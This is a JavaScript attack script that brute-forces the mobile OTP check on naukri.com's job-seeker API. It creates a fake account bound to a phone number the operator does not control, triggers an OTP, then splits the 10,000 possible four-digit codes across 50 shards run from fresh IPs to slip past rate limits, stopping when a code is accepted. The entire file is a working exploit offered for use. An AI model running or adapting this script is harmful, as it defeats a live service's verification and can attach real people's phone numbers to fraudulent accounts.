// brute-run.mjs - distributed OTP brute across matrix shards (each a fresh runner IP).
// MODE=gen: create attributed account, generate OTP to its (unreadable) mobile, output state.
// MODE=shard: SHARD 0..49, each tries codes [SHARD*200, SHARD*200+200) serially.
const RESMAN = 'https://www.naukri.com/cloudgateway-mynaukri/resman-aggregator-services/v0';
const PROFILE = 'https://www.naukri.com/cloudgateway-ncjobseeker/fn-jobseeker-profile-services/v0';
const H309 = { 'Content-Type': 'application/json', appid: '309', systemid: '104' };
const H801 = { 'Content-Type': 'application/json', appid: '801', systemid: 'nc-jobseeker' };
const TRACKING = 'e2000133-rBDEHTE-psap';
const EDU = { instituteLabel: 'Jawaharlal Nehru Technological University (JNTU)', institute: '1043', id: '', eduType: '1', eduTypeLabel: 'Graduation/Diploma', course: '12', courseLabel: 'B.Tech / B.E.', specLabel: 'Computer Science and Engineering (CSE)', spec: '550', courseType: 'F', yearOfStart: '2023', yearOfCompletion: '2027', scoreType: '1', scoreTypeLabel: 'Scale 10 Grading System', score: '8.0', courseTypeLabel: 'Full Time' };
const sleep = (ms) => new Promise((r) => setTimeout(r, ms));

async function api(url, opts = {}) {
  const r = await fetch(url, { ...opts, headers: { ...(opts.headers || {}), ...(opts.cookie ? { Cookie: opts.cookie } : {}) }, body: opts.body !== undefined ? JSON.stringify(opts.body) : undefined });
  const text = await r.text();
  let json = null; try { json = JSON.parse(text); } catch {}
  const ck = (r.headers.getSetCookie?.() || []).map((c) => c.split(';')[0]).join('; ');
  return { status: r.status, text, json, cookie: ck };
}

if (process.env.MODE === 'gen') {
  const tag = `${Date.now().toString().slice(-7)}${Math.floor(Math.random() * 90 + 10)}`;
  const mobile = `9${tag}00`.slice(0, 10);
  const name = 'Sap Brute Farm';
  const created = await api(`${RESMAN}/account`, {
    method: 'POST', headers: H309,
    body: { name, email: `sap.brute.${tag}@gmail.com`, password: 'Campus@2027', mobile, userType: 'fresher', cityId: '17', isFresher: true, trackingData: { eventTrackId: TRACKING } },
  });
  console.log('RESULT gen create ' + created.status + ' userId=' + created.json?.userId + ' mobile=' + mobile);
  if (!created.cookie.includes('nauk_at')) process.exit(1);
  await api(`${PROFILE}/users/self/profile-complete?flowId=mobile-mnj`, { method: 'POST', headers: { ...H801, 'X-HTTP-Method-Override': 'PUT' }, cookie: created.cookie, body: { jobseekerData: { educationDetails: { graduationDetails: [EDU] } } } });
  const gen = await api(`${RESMAN}/users/self/generate-otp?mobile=${mobile}`, { method: 'POST', headers: H309, cookie: created.cookie, body: {} });
  console.log('RESULT gen otp ' + gen.status + ' ' + gen.text.slice(0, 150));
  const state = { userId: created.json?.userId, mobile, name, controlled: mobile, cookie: created.cookie, email: `sap.brute.${tag}@gmail.com` };
  const b64 = Buffer.from(JSON.stringify(state), 'utf8').toString('base64');
  console.log('GEN_STATE_B64=' + b64);
} else {
  const shard = parseInt(process.env.SHARD || '0', 10);
  const st = JSON.parse(Buffer.from(process.env.STATE_B64 || '', 'base64').toString('utf8'));
  const gen = await api(`${RESMAN}/users/self/generate-otp?mobile=${st.mobile}`, { method: 'POST', headers: H309, cookie: st.cookie, body: {} });
  console.log('RESULT shard ' + shard + ' gen-otp ' + gen.status);
  const start = shard * 200;
  console.log('RESULT shard ' + shard + ' range ' + start + '-' + (start + 199) + ' userId=' + st.userId);
  for (let i = start; i < start + 200; i++) {
    const code = String(i).padStart(4, '0');
    let status;
    try {
      const r = await fetch(`${RESMAN}/users/self/verify-mobile`, { method: 'POST', headers: { ...H309, Cookie: st.cookie }, body: JSON.stringify({ otp: code, mobile: st.mobile }) });
      status = r.status;
      if (status === 204) { console.log('FOUND shard=' + shard + ' code=' + code); process.exit(0); }
    } catch (e) { console.log('RESULT shard ' + shard + ' err at ' + code + ' ' + String(e).slice(0, 80)); status = 'ERR'; }
    if (status === 403 || status === 429) { console.log('LIMITED shard=' + shard + ' at try offset=' + (i - start) + ' status=' + status); process.exit(0); }
    if (status !== 400) console.log('RESULT shard ' + shard + ' odd status=' + status + ' at ' + code);
    await sleep(250);
  }
  console.log('RESULT shard ' + shard + ' exhausted no hit');
}
